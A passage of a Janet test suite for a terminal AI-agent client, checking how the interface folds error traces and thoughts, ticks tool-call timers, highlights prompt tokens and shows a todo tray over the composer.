  (check (deep= @["■ Error: turn failed: overloaded · 1 more line"] (shown notice)) "a flip folds it in Developer")
  (put lay/scope :detail :standard)
  (check (= 3 (length (shown notice))) "and unfolds it in Standard")
  (def call (ig/make-row {:kind :tool-call :tool-status "error" :error-p true :text "error: boom\n  in f [x.janet]"}))
  (def [l] (lay/call-error-llines call))
  (check (= "error: boom · 1 more line" (l :text)) "a failed call: its summary")
  (check (= call (lay/fold-block (l :owner))) "owned by a stand-in for the call's fold")
  (check (= call (lay/fold-block @{:fold-of call})) "a stand-in names the block it folds")
  (check (nil? ((first (lay/call-error-llines (ig/make-row {:kind :tool-call :tool-status "error" :text "boom"}))) :owner))
         "a one-line error is no fold")
  (lay/toggle-fold (lay/scope :folds) call)
  (check (deep= @["error: boom ▾" "error: boom" "  in f [x.janet]"] (map |($ :text) (lay/call-error-llines call)))
         "unfolded: ▾ over every line")
  (def open (lay/call-error-llines call))
  (check (all |(= ((first open) :owner) ($ :owner)) open) "each row the stand-in's")
  (put lay/scope :folds nil))

(deftest "mouse: a click on a failure's summary unfolds it, a second folds it"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 100 40))
  (def st (model :state))
  (ig/apply-event st (ev "turn.input_committed" {"content" "hi" "disposition" "started" "role" "user"}))
  (ig/apply-event st (ev "turn.started" {}))
  (ig/apply-event st (ev "turn.tool_call_started" {"call-id" "c1" "tool-name" "eval" "arguments" "{\"code\":\"(boom)\"}"}))
  (ig/apply-event st (ev "turn.tool_result" {"call-id" "c1" "tool-name" "eval" "failed" true
                                             "result" "error: unknown symbol boom\n  in thunk [eval] on line 1, column 1\n  in run [cell.janet] on line 4, column 2"}))
  (ig/apply-event st (ev "turn.failed" {"error" "provider error 500\n{\"error\":{\"message\":\"upstream overloaded\"}}"}))
  (frame/render-state model)
  (defn frame-text [] (map mouse/plain-frame-row (frame/compose-frame model)))
  (defn shows [s] (find |(string/find s $) (frame-text)))
  (defn click-on [s]
    (def y (inc (find-index |(string/find s $) (frame-text))))
    (frame/update model (msg/mouse :click 12 y :button :left))
    (frame/update model (msg/mouse :release 12 y :button :left)))
  (check (shows "turn failed: upstream overloaded · 1 more line") "Standard: the turn's failure in one line")
  (click-on "upstream overloaded · 1 more line")
  (check (shows "upstream overloaded ▾") "the click unfolded it")
  (check (shows "turn failed: provider error 500") "its whole text under it")
  (check (nil? (model :expanded-tool-call)) "the accordion is not touched")
  (click-on "upstream overloaded ▾")
  (check (not (shows "provider error 500")) "a second click folds it")
  # The call's error, in its open run.
  (click-on "Ran 1 command")
  (def run (model :expanded-tool-call))
  (check run "the run is open")
  (check (shows "⎿ error: unknown symbol boom · 2 more lines") "the call's error in one line")
  (check (not (shows "in thunk")) "its trace folded")
  (click-on "unknown symbol boom · 2 more lines")
  (check (shows "unknown symbol boom ▾") "the click unfolded it")
  (check (shows "in thunk [eval]") "its trace under it")
  (check (= run (model :expanded-tool-call)) "the run stays open")
  (click-on "in run [cell.janet]")
  (check (not (shows "in thunk")) "a click on its words folds it back")
  (check (= run (model :expanded-tool-call)) "the run still open")
  # Developer: the turn's failure unfolded, a click folds it.
  (frame/toggle-tool-detail model :developer)
  (frame/render-state model)
  (check (shows "turn failed: provider error 500") "Developer: every line")
  (click-on "upstream overloaded ▾")
  (check (shows "upstream overloaded · 1 more line") "the click folded it to its summary")
  (check (not (shows "provider error 500")) "its other lines gone"))

(deftest "a several-line failure in the composer status: its summary, or every line in Developer"
  (def model (m/make-model))
  (put model :term-width 80)
  (put model :term-height 40)
  (composer/show-status model "error: nope\n  in f [x.janet] on line 1, column 1" :error-p true)
  (check (= "error: nope · 1 more line" ((model :composer-status) :text)) "Standard: one line")
  (composer/show-status model "plain\nnews" )
  (check (= "plain\nnews" ((model :composer-status) :text)) "news is not a failure")
  (put model :tool-detail :developer)
  (composer/show-status model "error: nope\n  in f [x.janet] on line 1, column 1" :error-p true)
  (check (= "error: nope\n  in f [x.janet] on line 1, column 1" ((model :composer-status) :text)) "Developer: all of it"))

(deftest "a status over an empty composer stands clear of the cursor, so it is not read as typed"
  (def model (m/make-model))
  (put model :term-width 80)
  (put model :term-height 40)
  (composer/show-status model "Completed")
  (def [lines under] (composer/composer-status-lines model 60))
  (check (deep= @["  Completed"] lines) "two cells past the cursor")
  (check (not under) "over the empty composer")
  (editor/insert (model :editor) "draft")
  (composer/show-status model "a\nb")
  (def [held under2] (composer/composer-status-lines model 60))
  (check (and under2 (deep= @["a" "b"] held)) "under a draft it keeps the margin"))

(deftest "a running call's time ticks from its start by the scope's clock, whole seconds"
  (defn call [& kvs] (table :kind :tool-call :tool-name "eval" :tool-args "{\"code\":\"(sleep 9)\"}" ;kvs))
  (defn took [row] ((lay/call-line-parts row) 5))
  (put lay/scope :now-ms 1000)
  (check (= "0s" (took (call :tool-status "running" :started-ms 400))) "just started")
  (put lay/scope :now-ms 46900)
  (check (= "45s" (took (call :tool-status "running" :started-ms 1000))) "whole seconds, no tenths")
  (check (= "45s" (took (call :tool-status "background" :started-ms 1000))) "a backgrounded call ticks too")
  (put lay/scope :now-ms 126999)
  (check (= "2m 05s" (took (call :tool-status "running" :started-ms 1000))) "past a minute")
  (check (= "0s" (took (call :tool-status "running" :started-ms 200000))) "a start ahead of the clock reads 0s")
  (check (= "1.2s" (took (call :tool-status "complete" :started-ms 1000 :ended-ms 2200))) "an ended call keeps its own time")
  (check (nil? (took (call :tool-status "running"))) "no start, no time")
  (def row (call :tool-status "running" :started-ms 1000))
  (put lay/scope :now-ms 5000)
  (put lay/scope :detail :developer)
  (def text |(string/join ((lay/row-display-block row :width 80) :plain-lines) "\n"))
  (def a (text))
  (put lay/scope :now-ms 5900)
  (check (= a (text)) "within the same second the block is the cached one")
  (put lay/scope :now-ms 6000)
  (def b (text))
  (check (and (string/find "running · 4s" a) (string/find "running · 5s" b)) "the next second repaints it")
  (put lay/scope :detail :standard)
  (put lay/scope :now-ms nil))

(deftest "frame: a running call's time ticks once a second on the model's clock"
  (def model (m/make-model :session-id "s-1"))
  (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
  (put model :tool-detail :developer)
  (frame/update model (msg/window-size 80 24))
  (def start (format/iso-8601-ms "2026-01-01T10:00:00.000Z"))
  (put model :now-ms (+ start 3200))
  (defn frame-of [payload] @{:type :gateway-frame :frame {"payload" payload}})
  (frame/update model (frame-of {"type" "session_stream_event" "frame" {"event" (ev "turn.started" {"model" "m1" "provider" "mock"})}}))
  (frame/update model (frame-of {"type" "session_stream_event"
                                 "frame" {"event" (ev "turn.tool_call_started" {"call-id" "c1" "tool-name" "eval" "arguments" "{\"code\":\"(sleep 9)\"}"})}}))
  (frame/update model (msg/tick))
  (defn text [] (string/join (map mouse/plain-frame-row (frame/compose-frame model)) "\n"))
  (check (string/find "running · 3s" (text)) "the call shows how long it has run")
  (put model :now-ms (+ start 4100))
  (frame/update model (msg/tick))
  (check (string/find "running · 4s" (text)) "the next second's tick repaints it")
  (put lay/scope :now-ms nil))

(deftest "ingest: a backgrounded call has no time until its eval exits"
  (def st (ig/make-state))
  (defn at [type payload stamp]
    {"type" type "payload" payload "metadata" {"turn_id" "t1" "occurred_at" stamp}})
  (ig/apply-event st (at "turn.tool_call_started" {"call-id" "c1" "tool-name" "eval" "arguments" "{\"code\":\"(sleep 60)\"}"}
                         "2026-01-01T10:00:00.000Z"))
  (ig/apply-event st (at "turn.tool_result" {"call-id" "c1" "tool-name" "eval" "result" "backgrounded"
                                             "metadata" {"background_shell" {"status" "running"}}}
                         "2026-01-01T10:00:02.000Z"))
  (defn row [] (find |(= :tool-call ($ :kind)) (ig/transcript-rows st)))
  (put lay/scope :now-ms nil)
  (check (and (nil? ((row) :ended-ms)) (nil? ((lay/call-line-parts (row)) 5))) "detached: no end, no time yet")
  (def detached ((lay/run-tail-lline (row) 100) :text))
  (check (string/has-suffix? " · in the background" (string/trimr detached)) (string "a part of its own: " detached))
  (ig/apply-event st (at "turn.tool_result" {"call-id" "c1" "tool-name" "eval" "result" ""
                                             "metadata" {"background_shell" {"status" "exited" "exit_code" 0}}}
                         "2026-01-01T10:01:05.500Z"))
  (check (= "1m 05s" ((lay/call-line-parts (row)) 5)) "exited: from its start to its exit")
  (def line ((lay/run-tail-lline (row) 100) :text))
  (check (string/find " · background · 1m 05s" line) (string "it still says it ran in the background: " line)))

(deftest "a thought folds: ▸ its header in Standard, ▾ and its words in Developer"
  (put lay/scope :expanded nil)
  (put lay/scope :folds (table/weak-keys 8))
  (defn shown [row] (map string/trimr ((lay/llines-rows (lay/row-llines row 60) 60) 1)))
  (def done (ig/make-row {:kind :reasoning :text "weighed **it**\nthen more" :hydrated true :thought-ms 2100 :reasoning-tokens 120}))
  (put lay/scope :detail :standard)
  (check (deep= @[" ▸ Thought · weighed it"] (shown done)) "Standard: one header row, the first line its summary")
  (check (deep= @[" ▸ Thinking… · the newest line"] (shown (ig/make-row {:kind :reasoning :text "a line\nthe newest line"})))
         "streaming: the live word, the newest line")
  (check (= 1 (length (shown (ig/make-row {:kind :reasoning :text (string/repeat "long words " 20) :hydrated true}))))
         "a long summary is cut to stay one row")
  # The bold word stops at its last byte, so the ellipsis is never cut mid-character.
  (defn bold-end [row] (((first (lay/row-llines row 60)) :spans) 0))
  (check (= 11 ((bold-end (ig/make-row {:kind :reasoning :text "weighing it"})) :end)) "Thinking…, bold through its …")
  (check (= 7 ((bold-end done) :end)) "Thought, bold to its t")
  (put lay/scope :detail :developer)
  (check (deep= @[" ▾ Thought · 2.1s · ~120 tokens" "   weighed it" "   then more"] (shown done))
         "Developer: expanded, its time and count over its words")
  (check (= " ▾ Thought · ~4 tokens" (first (shown (ig/make-row {:kind :reasoning :text "a guess at this" :hydrated true}))))
         "no count reported: a guess at its text")
  (lay/toggle-fold (lay/scope :folds) done)
  (check (deep= @[" ▸ Thought · weighed it"] (shown done)) "a flip collapses it in Developer")
  (put lay/scope :detail :standard)
  (check (= " ▾ Thought · 2.1s · ~120 tokens" (first (shown done))) "and expands it in Standard: the flip stays relative")
  (lay/toggle-fold (lay/scope :folds) done)
  (check (deep= @[" ▸ Thought · weighed it"] (shown done)) "a second flip gives the level back")
  (put lay/scope :folds nil))

(deftest "a thought's fold survives a re-layout and a click on its header flips it"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 80 24))
  (def st (model :state))
  (ig/apply-event st (ev "turn.input_committed" {"content" "hi" "disposition" "started" "role" "user"}))
  (ig/apply-event st (ev "turn.started" {}))
  (ig/apply-event st (ev "turn.assistant_message_completed"
                         {"message" {"content" "" "reasoning" "weighing the options\nsecond thought"}}))
  (ig/apply-event st (ev "turn.tool_call_started" {"call-id" "c1" "tool-name" "eval" "arguments" "{\"form\":\"(+ 1 2)\"}"}))
  (ig/apply-event st (ev "turn.tool_result" {"call-id" "c1" "tool-name" "eval" "result" "3"}))
  (ig/apply-event st (ev "turn.completed" {}))
  (frame/toggle-tool-detail model :developer)
  (frame/render-state model)
  (defn frame-text [] (map mouse/plain-frame-row (frame/compose-frame model)))
  (defn header-y [] (inc (find-index |(string/find "▾ Thought" $) (frame-text))))
  (check (find |(string/find "▾ Th" $) (frame-text)) "Developer: the thought shows expanded")
  (check (find |(string/find "second thought" $) (frame-text)) "its words under its header")
  (def y (header-y))
  (frame/update model (msg/mouse :click 6 y :button :left))
  (frame/update model (msg/mouse :release 6 y :button :left))
  (check (find |(string/find "▸ Th" $) (frame-text)) "the click collapsed it")
  (check (not (find |(string/find "second thought" $) (frame-text))) "its words are gone")
  (check (nil? (model :expanded-tool-call)) "the accordion is not touched")
  (frame/update model (msg/window-size 60 20))
  (check (find |(string/find "▸ Th" $) (frame-text)) "a resize keeps the flip")
  (frame/toggle-tool-detail model :standard)
  (frame/render-state model)
  # Standard folds the turn's work into its run; open it to see the thought.
  (def run-y (inc (find-index |(string/find "Ran 1 command" $) (frame-text))))
  (frame/update model (msg/mouse :click 6 run-y :button :left))
  (frame/update model (msg/mouse :release 6 run-y :button :left))
  (check (find |(string/find "▾ Th" $) (frame-text)) "in Standard the flipped thought shows expanded")
  (def y (inc (find-index |(string/find "▾ Th" $) (frame-text))))
  (frame/update model (msg/mouse :click 6 y :button :left))
  (frame/update model (msg/mouse :release 6 y :button :left))
  (check (find |(string/find "▸ Th" $) (frame-text)) "a second click folds it back")
  (check (model :expanded-tool-call) "the run stays open"))

(deftest "editor: the wrap kept across edits is the wrap made afresh"
  (math/seedrandom 7)
  (def e (editor/make-editor :width 23))
  (def pieces ["word " "x" " " "é" "日本" "averyveryverylongwordwiderthanarow " "a, b-c/d_e.f " "\n" "  "])
  # Made afresh on a copy: the editor's own memo carries on to the next edit.
  (defn fresh []
    (def c (table/clone e))
    (put c :fragment-memo nil) (put c :visual-memo nil)
    (editor/visual-rows c))
  (var bad nil)
  (for i 0 1500
    (def r (math/random))
    (cond
      (< r 0.45) (editor/insert e (pieces (math/floor (* (math/random) (length pieces)))))
      (< r 0.5) (editor/insert e (string/repeat "paste me " 30))
      (< r 0.65) (editor/handle-key e (msg/key :backspace))
      (< r 0.7) (editor/handle-key e (msg/key :delete))
      (< r 0.8) (editor/handle-key e (msg/key (if (< (math/random) 0.5) :left :right)))
      (< r 0.87) (editor/handle-key e (msg/key (if (< (math/random) 0.5) :up :down)))
      (< r 0.93) (editor/handle-key e (msg/key (if (< (math/random) 0.5) :home :end)))
      (put e :width (+ 10 (math/floor (* 30 (math/random))))))
    (def kept (array/slice (editor/visual-rows e)))
    (unless (or bad (deep= kept (fresh))) (set bad i)))
  (check (nil? bad) (string "every step agrees (first disagreement at step " bad ")")))

(deftest "composer: a named key on an empty draft types nothing"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 80 24))
  (each k [:backspace :insert :f1 :delete :home]
    (frame/update model (msg/key k)))
  (check (= "" (editor/value (model :editor))) "no key's name lands in the composer"))

(deftest "composer: Esc closes the slash menu for its draft; a `/' typed again opens it"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 80 24))
  (frame/update model (msg/key "/" :text "/"))
  (check (composer/composer-suggestions model) "the menu opens")
  (frame/update model (msg/key :escape))
  (check (not (composer/composer-suggestions model)) "Esc closes it")
  (frame/update model (msg/key :backspace))
  (frame/update model (msg/key "/" :text "/"))
  (check (composer/composer-suggestions model) "a / typed again opens it"))

(deftest "composer: Tab with no turn running and nothing to complete sends nothing"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 80 24))
  (each c "look at @zzqx" (frame/update model (msg/key (string/from-bytes c) :text (string/from-bytes c))))
  (frame/update model (msg/key :escape))
  (def [_ cmd] (frame/update model (msg/key :tab)))
  (check (nil? cmd) "no command goes out")
  (check (= "look at @zzqx" (editor/value (model :editor))) "the draft stays"))

(deftest "composer: Up and Down walk past a slash line in the history"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 80 24))
  (put model :history-loaded true)
  (put model :prompt-history @["first" "/models" "older"])
  (frame/update model (msg/key :up))
  (check (= "first" (editor/value (model :editor))))
  (frame/update model (msg/key :up))
  (check (= "/models" (editor/value (model :editor))) "the slash line")
  (check (not (composer/composer-suggestions model)) "opens no menu over the walk")
  (frame/update model (msg/key :up))
  (check (= "older" (editor/value (model :editor))) "Up walks on past it")
  (frame/update model (msg/key :down))
  (frame/update model (msg/key :down))
  (check (= "first" (editor/value (model :editor))) "and Down back"))

(deftest "composer: the slash menu shows on a 12- to 14-row window"
  (each h [12 13 14]
    (def model (m/make-model :session-id "s-1"))
    (frame/update model (msg/window-size 80 h))
    (frame/update model (msg/key "/" :text "/"))
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (check (= h (length rows)) (string h " rows: the frame fits"))
    (check (>= (length (filter |(string/find "/help" $) rows)) 1) (string h " rows: the menu shows"))
    (check (>= (length (filter |(string/find "/clear" $) rows)) 1) (string h " rows: more than one entry"))
    (check (some |(string/find "> /" $) rows) (string h " rows: the composer shows"))))

(deftest "frame: an ended turn's clock moves the live block no more"
  (def model (m/make-model :session-id "s-1"))
  (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
  (frame/update model (msg/window-size 80 24))
  (put model :turn-started-at (- (os/clock :monotonic) 5))
  (put model :turn-in-flight nil)
  (def k1 (frame/status-chrome-key model))
  (put model :turn-started-at (- (os/clock :monotonic) 9))
  (check (deep= k1 (frame/status-chrome-key model)) "no turn running: the key holds"))

(deftest "composer: an empty draft names the viewport key at its right"
  (def model (m/make-model :session-id "s-1"))
  (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
  (frame/update model (msg/window-size 100 30))
  (defn box-text [] (string/join (map mouse/plain-frame-row (frame/compose-frame model)) "\n"))
  (check (string/find "ctrl+o developer view" (box-text)) "Standard: the way to Developer")
  (check (find |(string/has-prefix? "   > " $) (string/split "\n" (box-text))) "the prompt's > mark")
  (frame/update model (msg/key "o" :mod msg/mod-ctrl))
  (check (string/find "ctrl+o standard view" (box-text)) "and back")
  (each c "hi" (frame/update model (msg/key (string/from-bytes c) :text (string/from-bytes c))))
  (check (not (string/find "standard view" (box-text))) "a draft takes the row"))

(deftest "prompt highlight: a known leading command, @paths and --flags"
  (check (deep= @[[0 7 :syntax-command] [8 16 :success] [17 24 :link]] (hl/prompt-spans "/models @a.janet --quiet"))
         "the command, then a path and a flag")
  (check (deep= @[[0 4 :syntax-command]] (hl/prompt-spans "/btw what is this")) "a bare known command")
  (check (deep= @[[0 4 :syntax-command]] (hl/prompt-spans "/NEW")) "an alias, case folded")
  (check (deep= @[[2 9 :syntax-command]] (hl/prompt-spans "  /models")) "blanks before it are allowed")
  (check (deep= @[[9 11 :success]] (hl/prompt-spans "/nosuch1 @x")) "an unknown command stays prose, its tokens still lit")
  (check (empty? (hl/prompt-spans "/")) "a bare slash is nothing")
  (check (empty? (hl/prompt-spans "see /models and a/b")) "a slash mid-text is prose")
  (check (empty? (hl/prompt-spans "/models" :command false)) "a line that does not open the prompt has no command")
  (check (deep= @[[0 6 :success]] (hl/prompt-spans "@src/x," :command false)) "trailing punctuation is left to the prose")
  (check (deep= @[[4 9 :success]] (hl/prompt-spans "see @a.md.")) "a sentence's full stop too")
  (check (deep= @[[0 13 :success]] (hl/prompt-spans "@\"my file.md\" now")) "a quoted path runs through its quote")
  (check (deep= @[[0 5 :success]] (hl/prompt-spans "@a\\|b x")) "a backslash carries the next byte")
  (check (deep= @[[0 2 :success]] (hl/prompt-spans "@a|b")) "a pipe ends the path")
  (check (empty? (hl/prompt-spans "mail a@b.com x--y @ -- --")) "no boundary, no name: prose")
  (check (deep= @[[0 7 :link]] (hl/prompt-spans "--dry-r=1")) "a flag stops at its name")
  (check (deep= @[[2 7 :link]] (hl/prompt-spans "(\t--fix)")) "a tab is a boundary; the paren ends the flag")
  # Multibyte text before a token: byte offsets past it, on codepoint boundaries.
  (def text "héllo — @dé.txt --vîte")
  (def spans (hl/prompt-spans text))
  (check (deep= @["@dé.txt" "--v"] (map (fn [[s e]] (string/slice text s e)) spans)) "offsets are the token's bytes")
  (check (deep= @[[4 6 :success]] (hl/prompt-spans "→ @x" :command false)) "the arrow is three bytes")
  (check (deep= @[[0 3 :success] [5 7 :success]] (hl/merge-spans @[[0 3 :success]] @[[1 4 :link] [5 7 :success]]))
         "a base span wins where an extra meets it")
  (check (deep= @[[0 2 :link] [4 7 :link]] (hl/clip-spans @[[3 8 :link] [10 13 :link]] 6 13)) "clipping shifts to the row"))

(deftest "prompt highlight: the composer's rows carry the tokens, across a wrap"
  (def e (ed-make "/models @src/very/long/main.janet" :width 16))
  (def rows (editor/visible-lines e))
  (def spans (composer/draft-token-spans e))
  (check (> (length rows) 2) "the draft wraps, the path cut mid-token")
  (check (deep= [0 7 :syntax-command] (first (spans 0))) "the command on the first row")
  (def lit (seq [i :range [0 (length rows)] [s en tone] :in (spans i) :when (= tone :success)] (string/slice (rows i) s en)))
  (check (and (> (length lit) 1) (= "@src/very/long/main.janet" (string/join lit)))
         "a token the wrap splits colours on every row it lands on")
  (check (all |(and (zero? ($ 0)) (= :success ($ 2))) (map first (array/slice spans 1))) "each continuation row opens lit")
  (def e2 (ed-make "fix it\n/models --x" :width 40))
  (check (deep= @[@[] @[[8 11 :link]]] (composer/draft-token-spans e2)) "a second line has no command, its flag still lit")
  # Painted: the composer's text keeps its bytes, the path paints in :success.
  (def model (m/make-model :session-id "s-1"))
  (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
  (frame/update model (msg/window-size 100 30))
  (each c "/models @notes.md" (frame/update model (msg/key (string/from-bytes c) :text (string/from-bytes c))))
  (def plain (map mouse/plain-frame-row (frame/compose-frame model)))
  (check (find |(string/find "> /models @notes.md" $) plain) "the plain row is unchanged")
  (theme/set-color-profile! :truecolor)
  (def painted (string/join (frame/compose-frame model) "\n"))
  (def [r g b] ((theme/style-for-tone :success) :fg))
  (theme/set-color-profile! :none)
  (def at (string/find "@notes.md" painted))
  (def sgr (last (string/find-all "\e[" (string/slice painted 0 at))))
  (check (string/find (string "38;2;" r ";" g ";" b) (string/slice painted sgr at)) "the path is :success"))

(deftest "prompt highlight: the transcript's user block and the queued rows"
  (def row (ig/make-row {:kind :text :role "user" :text "/models @a.md\nthen --fast /models"}))
  (def llines (lay/row-llines row 60))
  (check (deep= @[[0 7 :syntax-command] [8 13 :success]]
                (map |[($ :start) ($ :end) ($ :tone)] ((llines 0) :spans))) "the first line: command and path")
  (check (deep= @[[5 11 :link]] (map |[($ :start) ($ :end) ($ :tone)] ((llines 1) :spans))) "a later line: no command")
  (check (= :user-block ((llines 0) :tone)) "the block's own tone stays")
  (def wide (ig/make-row {:kind :text :role "user" :text (string (string/repeat "word " 10) "@some/long/path.janet")}))
  (def segs (let [l (first (lay/row-llines wide 30))] (lay/fragment-segs l 0 (length (l :text)))))
  (check (find |(and (= :success ($ :tone)) (string/has-prefix? "@some" ($ :text))) segs) "the span paints as a segment")
  (def [painted plains] (lay/llines-rows (lay/row-llines wide 30) 30))
  (check (> (length plains) 1) "the long prompt wraps")
  (check (deep= @[[8 15 :syntax-command] [16 20 :link]]
                (map |[($ :start) ($ :end) ($ :tone)] (lay/prompt-token-spans "/models --hi" true 8))) "a lead shifts the spans")
  (def queued @{:state @{:tail-rows @[@{:kind :pending-input :text "/btw why --short"}]}})
  (def [qp qplain] (paint/pending-input-rows queued 60))
  (check (string/find "queued: /btw why --short" (first qplain)) "the queued row keeps its words")
  (theme/set-color-profile! :truecolor)
  (def [qp] (paint/pending-input-rows queued 60))
  (def [r g b] ((theme/style-for-tone :link) :fg))
  (theme/set-color-profile! :none)
  (def at (string/find "--short" (first qp)))
  (check (string/find (string "38;2;" r ";" g ";" b) (string/slice (first qp) (last (string/find-all "\e[" (string/slice (first qp) 0 at))) at))
         "its flag paints in :link"))

(deftest "todo tray: session.todos folds, the tray docks over the composer while work is left"
  (def model (m/make-model :session-id "s-1"))
  (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
  (frame/update model (msg/window-size 80 24))
  (defn todos [items]
    (frame/update model @{:type :gateway-frame
                          :frame {"payload" {"type" "session_stream_event"
                                             "frame" {"event" (ev "session.todos" {"items" items})}}}}))
  (defn item [i status] {"text" (string "step " i) "status" status})
  (defn rows [] (map mouse/plain-frame-row (frame/compose-frame model)))
  (defn tray [] (filter |(string/find "step " $) (rows)))
  (def band-alone (do (frame/compose-frame model) (get-in model [:band :height])))
  (todos [(item 1 "done") (item 2 "in_progress") (item 3 "pending") {"status" "done"}])
  (check (deep= @[{:text "step 1" :status :done} {:text "step 2" :status :in-progress} {:text "step 3" :status :pending}]
                (get-in model [:state :todos]))
         "the fold keeps the items, the malformed one dropped")
  (def shown (rows))
  (def head (find-index |(string/find "Todos 1/3" $) shown))
  (check head "the heading counts done of all")
  (check (deep= @["   ✓ step 1" "   ▸ step 2" "   ○ step 3"]
                (map |(string/trimr $) (array/slice shown (inc head) (+ head 4))))
         "a row an item, its glyph")
  (check (string/has-prefix? "   >" (shown (+ head 5))) "the composer under it, past its pad row")
  (check (= (- band-alone 4) (get-in model [:band :height])) "the band gives the tray its rows")
  (check (= 24 (length shown)) "the frame keeps the window's rows")
  (todos (seq [i :range [0 9]] (item i (cond (< i 4) "done" (= i 4) "in_progress" "pending"))))
  (check (deep= @["   ✓ step 3" "   ▸ step 4" "   ○ step 5" "   ○ step 6" "     +5 more"]
                (map |(string/trimr $) (let [r (rows) h (find-index |(string/find "Todos 4/9" $) r)]
                                         (array/slice r (inc h) (+ h 6)))))
         "a long list collapses around the item in progress")
  (check (deep= [0 3 0] (composer/todo-tray-window [{:status :pending} {:status :pending} {:status :pending}] 5)) "short: all")
  (check (deep= [6 10 6] (composer/todo-tray-window (seq [i :range [0 10]] {:status (if (< i 9) :done :pending)}) 5))
         "nothing in progress: around the first not done, kept in range")
  (frame/update model (msg/window-size 80 13))
  (check (empty? (tray)) "a window with no room for it shows none")
  (frame/update model (msg/window-size 80 24))
  (todos [(item 1 "done") (item 2 "done")])
  (check (empty? (tray)) "all done: the tray goes")
  (check (= band-alone (get-in model [:band :height])) "and the band takes its rows back"))

(deftest "todo tray: a click on its heading folds it to that row and back"
  (def model (m/make-model :session-id "s-1"))
  (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
  (frame/update model (msg/window-size 80 24))
  (defn todos [items]
    (frame/update model @{:type :gateway-frame
                          :frame {"payload" {"type" "session_stream_event"
                                             "frame" {"event" (ev "session.todos" {"items" items})}}}}))
  (defn item [i status] {"text" (string "step " i) "status" status})
  (defn rows [] (map mouse/plain-frame-row (frame/compose-frame model)))
  (defn tray [] (filter |(string/find "step " $) (rows)))
  (defn click-heading []
    (def y (inc (find-index |(string/find "Todos " $) (rows))))
    (frame/update model (msg/mouse :click 6 y :button :left)))
  (def band-alone (do (frame/compose-frame model) (get-in model [:band :height])))
  (def four [(item 1 "done") (item 2 "in_progress") (item 3 "pending") (item 4 "pending")])
  (todos four)
  (check (find |(string/find "Todos 1/4 ▾" $) (rows)) "unfolded, the heading says it folds")
  (check (= 4 (length (tray))) "a row an item")
  (click-heading)
  (check (find |(string/find "Todos 1/4 ▸" $) (rows)) "a click folds it to the heading")
  (check (empty? (tray)) "the items go")
  (check (= (dec band-alone) (get-in model [:band :height])) (string "and the transcript takes their rows: " band-alone " " (get-in model [:band :height])))
  (todos [(item 1 "done") (item 2 "done") (item 3 "in_progress") (item 4 "pending")])
  (check (find |(string/find "Todos 2/4 ▸" $) (rows)) "the same items moving on stay folded")
  (click-heading)
  (check (= 4 (length (tray))) "a second click unfolds it")
  (click-heading)
  (check (empty? (tray)) "folded again")
  (todos [(item 5 "pending") (item 6 "pending")])
  (check (= 2 (length (tray))) "a list of other items comes unfolded")
  (check (nil? (model :todos-folded)) "the fold let go"))

(deftest "session folder: every route into a session takes it from the session's own facts"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 80 24))
  (defn payload [p] (frame/update model @{:type :gateway-frame :frame {"payload" p}}))
  (defn created [dir] {"event" (ev "session.created" {"cwd" dir "kind" "shell"})})
  # The launch session's replay carries its birth.
  (payload {"type" "session_stream_resumed" "replay_chunk_index" 0 "replay_chunk_final" true
            "accumulated_frames" [(created "/work/launch")]})
  (check (= "/work/launch" (model :session-cwd)) "the replay's session.created folds its folder")
  # A move-sessions moves it.
  (payload {"type" "session_stream_event" "frame" {"event" (ev "session.moved" {"cwd" "/work/moved"})}})
  (check (= "/work/moved" (model :session-cwd)) "a live session.moved moves it")
  # /resume, /fork, /new and the ctrl+s picker land as a switch, then the replay.
  (frame/update model @{:type :session-switched :session-id "s-2"})
  (check (nil? (model :session-cwd)) "a switch lets the old folder go")
  (payload {"type" "session_stream_resumed" "replay_chunk_index" 0 "replay_chunk_final" true
            "accumulated_frames" [(created "/work/two")]})
  (check (= "/work/two" (model :session-cwd)) "the new session's replay brings its own")
  (frame/switch-session model "s-3")
  (payload {"type" "session_stream_resumed" "resumed_after" 5 "cwd" "/work/three" "accumulated_frames" []})
  (check (= "/work/three" (model :session-cwd)) "a resume past the birth reads it from the replay's payload")
  (payload {"type" "session_stream_resumed" "resumed_after" 9 "accumulated_frames" []})
  (check (= "/work/three" (model :session-cwd)) "a re-attach without one keeps it"))

(deftest "todo tray: the pointer over its heading lights it, moving away unlights"
  (def model (m/make-model :session-id "s-1"))
  (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
  (theme/set-color-profile! :ansi256)
  (frame/update model (msg/window-size 80 24))
  (frame/update model @{:type :gateway-frame
                        :frame {"payload" {"type" "session_stream_event"
                                           "frame" {"event" (ev "session.todos"
                                                                {"items" [{"text" "step 1" "status" "in_progress"}
                                                                          {"text" "step 2" "status" "pending"}]})}}}})
  (defn painted [] (frame/compose-frame model))
  (defn heading-y [] (find-index |(string/find "Todos " $) (map mouse/plain-frame-row (painted))))
  (def y (heading-y))
  (def dark ((painted) y))
  (frame/update model (msg/mouse :motion 6 (inc y)))
  (check (model :tray-hover) "resting on the heading notes the hover")
  (def lit ((painted) y))
  (check (not= dark lit) "the heading lights")
  (check (string/find "Todos 0/2 ▾" (mouse/plain-frame-row lit)) "its words unchanged")
  (frame/update model (msg/mouse :motion 6 (- y 3)))
  (check (not (model :tray-hover)) "moving away lets the hover go")
  (check (= dark ((painted) y)) "and the heading unlights")
  (theme/set-color-profile! :none))

(deftest "todo tray: a replay brings it back, a replay without it drops it, a short window keeps the band"
  (def model (m/make-model :session-id "s-1"))
  (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
  (frame/update model (msg/window-size 80 24))
  (defn payload [p] (frame/update model @{:type :gateway-frame :frame {"payload" p}}))
  (defn todos-ev [items] (ev "session.todos" {"items" items}))
